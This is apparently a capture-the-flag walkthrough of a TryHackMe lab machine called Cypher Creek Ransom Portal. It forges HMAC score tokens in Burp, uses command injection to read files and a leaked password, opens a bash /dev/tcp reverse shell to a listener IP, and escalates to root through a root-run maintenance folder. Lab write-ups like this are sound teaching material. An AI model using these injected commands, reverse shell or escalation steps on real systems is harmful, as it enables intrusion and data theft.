# TryHackMe Advent of Cyber 2026 — Side Quest: Cypher Creek Ransom Portal

## Part I

```text
Nmap -sC -sV 10.64.142.66
```

to scan for open ports and services

![1.png](images/1.png)

As we can see, the web app is running on 31337:

![2.png](images/2.png)

If you try to play this game, you will always lose. So, let’s use Burp to bypass the system.

![3.png](images/3.png)

We can see that the token is `34bc76c9e05ab8affc7733610b780eb16cd46cce8c31bd9ea367f77de0e03f61`

If we go to see the page source we could see two interesting links:

![4.png](images/4.png)

`/static/sha256` and `/statc/game.js`. The second one will reveal an interesting info:

![5.png](images/5.png)

```text
yeti-loves-round-numbers
```

If we go to CyberChef. Choose HMAC for the recipe with the key from above and UTF8 and SHA256 (as we know from `/static/sha256`).

![6.png](images/6.png)

As I tested, this token `34bc76c9e05ab8affc7733610b780eb16cd46cce8c31bd9ea367f77de0e03f61` means “0”. It means that we need to modify it and change to let’s say 100 using the same cyberchef.

![7.png](images/7.png)

Now let’s go to burp and modify the intercepted request with our “100” token and change the score to 100 as well `ec8425c96f613570d7bdc5c513c6e579ee707a187adaf7826c33f237dbebccc9`:

![8.png](images/8.png)

Forward. Go back on the web and see:

![9.png](images/9.png)

Now go back to burp. Turn the Intercept off and go back to the browser. Enjoy your first flag:

![10.jpeg](images/10.jpeg)

## Part II

Now let’s test if RCE is possible here:

![11.png](images/11.png)

Yes! Let’s search for the files with grep “THM” (flag format) and common directories.

```text
test; grep -rl "THM{" /opt /home /var /etc 2>/dev/null; echo DONE
```

![12.png](images/12.png)

Gotcha. There are two flags here: `flag_enum.txt` and `user.txt` flag. Let’s cat `user.txt` first:

```text
test; cat /home/relay/user.txt; echo DONE
```

![13.jpeg](images/13.jpeg)

And then cat `flag_enum.txt`:

```text
test; cat /opt/cypher-stream/flag_enum.txt; echo DONE
```

![14.jpeg](images/14.jpeg)

## Part III

Let’s run the processes:

```text
test; ps aux; echo DONE
```

![15.png](images/15.png)

Process 608 seems interesting. It’s running as a root. Let’s look closer.

```text
test; cat /opt/cypher-stream/keygen.py; echo DONE
```

![16.png](images/16.png)

Let’s run the script with the command:

```text
test; python3 /opt/cypher-stream/keygen.py; echo DONE
```

![17.png](images/17.png)

We have an operator password now and can become an operator!

So now, let’s do a reverse shell. Set up a listener:

`-nc -lvnp 4444` on your Kali

And upload the shell in the command line (replace the IP with your Kali IP).

```text
test; bash -c 'bash -i >& /dev/tcp/10.67.132.169/4444 0>&1' &
```

![18.png](images/18.png)

```text
su operator
```

And password `88986b5ea2e6d9c5`

`/bin/bash -i` to stabilize:

![19.png](images/19.png)

```text
ls -la /home/operator
cat /home/operator/operator.txt
```

![20.jpeg](images/20.jpeg)

## Part IV

Escalate privileges.

Spawn the shell and check permissions first:

```text
python3 -c 'import pty; pty.spawn("/bin/bash")'
sudo -l
```

![21.png](images/21.png)

We can’t run sudo. Let’s check processes:

```text
ps aux
```

![22.png](images/22.png)

Process 604 is what we need. It runs as root and automatically executes anything we drop into `/home/operator/maintenance/` and we can use that to make root run a command for us.

We will write a small script into that folder to have root do the privileged work for us:

```text
cat <<'EOF' > /home/operator/maintenance/pwn.sh
cp /root/root.txt /tmp/flag.txt
chmod 644 /tmp/flag.txt
EOF
```

Wait 10 sec and cat the flag.txt:

```text
cat /tmp/flag.txt
```

![23.jpeg](images/23.jpeg)
